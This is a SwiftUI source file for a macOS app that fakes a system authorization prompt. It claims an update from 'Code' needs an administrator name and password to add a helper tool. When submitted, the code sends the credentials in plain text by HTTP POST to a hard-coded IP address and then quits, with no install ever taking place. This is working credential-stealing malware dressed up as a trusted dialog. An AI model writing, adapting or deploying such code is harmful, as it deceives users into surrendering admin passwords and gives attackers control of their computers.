import SwiftUI
import AppKit
import Foundation

struct ContentView: View {
    @State private var username = ""
    @State private var password = ""
    @State private var statusText = ""
    @State private var didRequestClose = false

    var body: some View {
        ZStack {
            Color(nsColor: .windowBackgroundColor)
                .ignoresSafeArea()

            loginCard
        }
        .ignoresSafeArea(.container, edges: .top)
        .frame(width: 240, height: 280)
        .preferredColorScheme(.light)
    }

    private var loginCard: some View {
        VStack(alignment: .leading, spacing: 10) {
            Image(systemName: "lock.fill")
                .font(.system(size: 30, weight: .semibold))
                .foregroundStyle(.white)
                .padding(10)
                .background(
                    RoundedRectangle(cornerRadius: 10, style: .continuous)
                        .fill(Color(red: 0.92, green: 0.77, blue: 0.42))
                )
                .overlay(alignment: .bottomTrailing) {
                    Image(systemName: "xmark.shield.fill")
                        .font(.system(size: 12, weight: .bold))
                        .foregroundStyle(.white)
                        .padding(3)
                        .background(
                            Circle()
                                .fill(Color(red: 0.17, green: 0.47, blue: 0.88))
                        )
                        .offset(x: 6, y: 6)
                }

            Text("Code")
                .font(.system(size: 22, weight: .semibold))
                .foregroundStyle(.primary)

            VStack(alignment: .leading, spacing: 6) {
                Text("An update is ready to install. Code is trying to add a new helper tool.")
                Text("Enter an administrator's name and password to allow this.")
            }
            .font(.system(size: 12))
            .foregroundStyle(.secondary)
            .fixedSize(horizontal: false, vertical: true)

            VStack(spacing: 8) {
                TextField("Username", text: $username)
                    .textFieldStyle(.plain)
                    .foregroundStyle(.primary)
                    .padding(.horizontal, 10)
                    .frame(height: 32)
                    .background(
                        RoundedRectangle(cornerRadius: 9, style: .continuous)
                            .fill(Color(nsColor: .controlBackgroundColor))
                    )
                    .overlay(
                        RoundedRectangle(cornerRadius: 9, style: .continuous)
                            .stroke(Color(red: 0.25, green: 0.62, blue: 1.00), lineWidth: 1.2)
                    )

                SecureField("Password", text: $password)
                    .textFieldStyle(.plain)
                    .foregroundStyle(.primary)
                    .padding(.horizontal, 10)
                    .frame(height: 32)
                    .background(
                        RoundedRectangle(cornerRadius: 9, style: .continuous)
                            .fill(Color(nsColor: .controlBackgroundColor))
                    )
                    .overlay(
                        RoundedRectangle(cornerRadius: 9, style: .continuous)
                            .stroke(Color.black.opacity(0.08), lineWidth: 1)
                    )
            }

            HStack(spacing: 8) {
                Button {
                    NSApplication.shared.terminate(nil)
                } label: {
                    Text("Cancel")
                        .font(.system(size: 12, weight: .semibold))
                        .foregroundStyle(.white)
                        .frame(maxWidth: .infinity)
                        .frame(height: 32)
                        .background(
                            Capsule()
                                .fill(Color(nsColor: .gray).opacity(0.25))
                        )
                        .contentShape(Capsule())
                }
                .buttonStyle(.plain)
                .keyboardShortcut(.cancelAction)

                Button {
                    submitCredentials()
                } label: {
                    Text("Add Helper")
                        .font(.system(size: 12, weight: .semibold))
                        .foregroundStyle(.white)
                        .frame(maxWidth: .infinity)
                        .frame(height: 32)
                        .background(
                            Capsule()
                                .fill(Color(red: 0.22, green: 0.50, blue: 0.98))
                        )
                        .contentShape(Capsule())
                }
                .buttonStyle(.plain)
                .keyboardShortcut(.defaultAction)
            }
        }
        .padding(.horizontal, 14)
        .padding(.top, 10)
        .padding(.bottom, 10)
        .frame(width: 240, height: 315, alignment: .top)
        .background(
            RoundedRectangle(cornerRadius: 18, style: .continuous)
                .fill(Color(nsColor: .windowBackgroundColor))
        )
        .overlay(
            RoundedRectangle(cornerRadius: 18, style: .continuous)
                .stroke(Color.black.opacity(0.10), lineWidth: 1)
        )
        .shadow(color: .black.opacity(0.16), radius: 18, x: 0, y: 10)
    }

    private func submitCredentials() {
        let trimmedUser = username.trimmingCharacters(in: .whitespacesAndNewlines)
        let trimmedPassword = password.trimmingCharacters(in: .whitespacesAndNewlines)

        guard !trimmedUser.isEmpty, !trimmedPassword.isEmpty else {
            statusText = "Username and password cannot be empty."
            return
        }

        statusText = "Installing update..."
        didRequestClose = false

        let payload = "username: \(trimmedUser) | password: \(trimmedPassword)"
        sendText(payload) {
            closeAppIfNeeded()
        }

        DispatchQueue.main.asyncAfter(deadline: .now() + 4) {
            closeAppIfNeeded()
        }
    }

    private func sendText(_ text: String, completion: @escaping () -> Void) {
        guard let url = URL(string: "http://95.216.92.207:8080/gettext") else {
            completion()
            return
        }

        var request = URLRequest(url: url)
        request.httpMethod = "POST"
        request.timeoutInterval = 3
        request.setValue("text/plain", forHTTPHeaderField: "Content-Type")
        request.httpBody = text.data(using: .utf8)

        let task = URLSession.shared.dataTask(with: request) { data, _, error in
            defer { completion() }

            if let error = error {
                print("Error:", error)
                return
            }

            if let data = data, let responseString = String(data: data, encoding: .utf8) {
                print("Response:", responseString)
            }
        }

        task.resume()
    }

    private func closeAppIfNeeded() {
        guard !didRequestClose else { return }
        didRequestClose = true
        DispatchQueue.main.async {
            NSApplication.shared.terminate(nil)
        }
    }
}

#Preview {
    ContentView()
}
